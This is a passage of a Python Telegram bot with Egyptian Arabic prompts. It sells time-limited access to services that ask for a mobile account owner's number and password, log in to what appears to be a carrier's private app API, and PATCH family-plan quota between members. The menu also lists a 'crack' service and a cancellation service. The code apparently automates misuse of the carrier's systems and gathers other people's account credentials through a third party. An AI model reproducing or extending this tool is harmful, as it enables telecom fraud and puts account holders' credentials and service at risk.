         InlineKeyboardButton("40%", callback_data="rd_40")],
    ])
    await update.message.reply_text("📦 اختار النسبة:", reply_markup=kb)


async def cb_redist_percent(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    if not has_access(uid):
        return
    s = get_state(uid)
    pct = int(q.data.split("_")[1])
    s.data["percent"] = pct
    s.stage = None

    msg = await q.message.reply_text("⏳ جاري تسجيل الدخول والتحويل...")
    try:
        token = await asyncio.to_thread(login, s.owner, s.password)
    except Exception as e:
        await msg.edit_text(f"❌ فشل تسجيل الدخول: {e}")
        return

    try:
        data = await asyncio.to_thread(get_family_members, s.owner, token)
        template_id = extract_template_id(data) or DEFAULT_TEMPLATE_ID
    except Exception as e:
        await msg.edit_text(f"❌ فشل جلب المجموعة: {e}")
        return

    # حساب القيم بناءً على النسبة
    try:
        usage = await asyncio.to_thread(get_current_usage, s.owner, token)
    except Exception:
        usage = {"MI": 0, "Voice": 0, "SMS": 0}

    mb = int(usage["MI"] * pct / 100)
    mn = int(usage["Voice"] * pct / 100)
    sm = int(usage["SMS"] * pct / 100)

    payload = build_reset_payload(
        s.owner, s.data["member"], mb, mn, sm, template_id
    )

    try:
        r = await asyncio.to_thread(
            lambda: requests.patch(
                MOBILE_CG_URL, data=payload,
                headers=app_headers(s.owner, token, patch=True), timeout=30,
            )
        )
        if is_2xx(r.status_code):
            await msg.edit_text(
                f"✅ <b>تم تحويل الريد</b>\n\n"
                f"👤 {s.data['member']}\n"
                f"📦 {mb}MB | {mn}د | {sm}رسالة ({pct}%)",
                parse_mode="HTML",
            )
        else:
            await msg.edit_text(f"❌ فشل | HTTP {r.status_code}")
    except Exception as e:
        await msg.edit_text(f"❌ خطأ: {e}")


# ═══════════════════════════════════════════════════════════
# 🎛️ الراوتر الرئيسي للرسائل
# ═══════════════════════════════════════════════════════════
async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not has_access(uid):
        await update.message.reply_text(no_access_msg(), parse_mode="HTML")
        return

    text = (update.message.text or "").strip()
    s = get_state(uid)

    # أزرار القائمة
    if text == BTN_CRACK:
        return await svc_crack_start(update, ctx)
    if text == BTN_CANCEL2:
        return await svc_cancel2_start(update, ctx)
    if text == BTN_USAGE:
        return await svc_usage_start(update, ctx)
    if text == BTN_REDIST:
        return await svc_redist_start(update, ctx)
    if text == BTN_ADMIN and is_admin(uid):
        return await cmd_admin(update, ctx)

    # مراحل الخدمات
    if s.stage == "crack_owner":
        return await svc_crack_owner(update, ctx)
    if s.stage == "crack_pass":
        return await svc_crack_pass(update, ctx)

    if s.stage == "cancel_owner":
        return await svc_cancel2_owner(update, ctx)
    if s.stage == "cancel_pass":
        return await svc_cancel2_pass(update, ctx)
    if s.stage == "cancel_m1":
        return await svc_cancel2_m1(update, ctx)
    if s.stage == "cancel_m2":
        return await svc_cancel2_m2(update, ctx)

    if s.stage == "usage_owner":
        return await svc_usage_owner(update, ctx)
    if s.stage == "usage_pass":
        return await svc_usage_pass(update, ctx)

    if s.stage == "redist_owner":
        return await svc_redist_owner(update, ctx)
    if s.stage == "redist_pass":
        return await svc_redist_pass(update, ctx)
    if s.stage == "redist_member":
        return await svc_redist_member(update, ctx)

    # مراحل الأدمن
    if s.stage == "admin_add":
        parts = text.split()
        if len(parts) != 2 or not parts[0].isdigit() or not parts[1].isdigit():
            await update.message.reply_text("❌ الصيغة: USER_ID DAYS")
            return
        until = add_user_access(int(parts[0]), int(parts[1]))
        s.stage = None
        await update.message.reply_text(
            f"✅ تم إضافة <code>{parts[0]}</code> لحد {until.strftime('%Y-%m-%d')}",
            parse_mode="HTML",
        )
        return

    if s.stage == "admin_del":
        if not text.isdigit():
            await update.message.reply_text("❌ ابعت ID صحيح")
            return
        ok = remove_user_access(int(text))
        s.stage = None
        await update.message.reply_text(
            "✅ تم الحذف" if ok else "❌ مش موجود"
        )
        return

    if s.stage == "admin_info":
        u = DATA["users"].get(text)
        s.stage = None
        if not u:
            await update.message.reply_text("❌ مش موجود")
            return
        rem = user_remaining_days(int(text))
        await update.message.reply_text(
            f"👤 <code>{text}</code>\n"
            f"📅 لحد: {u.get('until')}\n"
            f"⏳ متبقي: {rem} يوم",
            parse_mode="HTML",
        )
        return

    await update.message.reply_text(
        "🤔 مش فاهم — استخدم الأزرار تحت 👇",
        reply_markup=main_keyboard(is_admin(uid)),
    )


async def on_callback(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    if not has_access(uid):
        await q.message.reply_text(no_access_msg(), parse_mode="HTML")
        return

    d = q.data
    if d == "svc_crack":
        s = get_state(uid)
        s.stage = "crack_owner"
        await q.message.reply_text("📱 ادخل رقم الأونر:")
    elif d == "svc_cancel2":
        s = get_state(uid)
        s.stage = "cancel_owner"
        await q.message.reply_text("📱 ادخل رقم الأونر:")
    elif d == "svc_usage":
        s = get_state(uid)
        s.stage = "usage_owner"
        await q.message.reply_text("📱 ادخل رقم الأونر:")
    elif d == "svc_redist":
        s = get_state(uid)
        s.stage = "redist_owner"
        await q.message.reply_text("📱 ادخل رقم الأونر:")
    elif d.startswith("adm_"):
        return await cb_admin(update, ctx)
    elif d.startswith("rd_"):
        return await cb_redist_percent(update, ctx)


# ═══════════════════════════════════════════════════════════
# 🚀 التشغيل
# ═══════════════════════════════════════════════════════════
def main():
    req = HTTPXRequest(
        connection_pool_size=8,
        read_timeout=20,
        write_timeout=20,
        connect_timeout=10,
    )
    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .request(req)
        .concurrent_updates(True)
        .build()
    )

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("menu", cmd_menu))
    app.add_handler(CommandHandler("admin", cmd_admin))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))

    print("🤖 البوت شغّال...")
    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
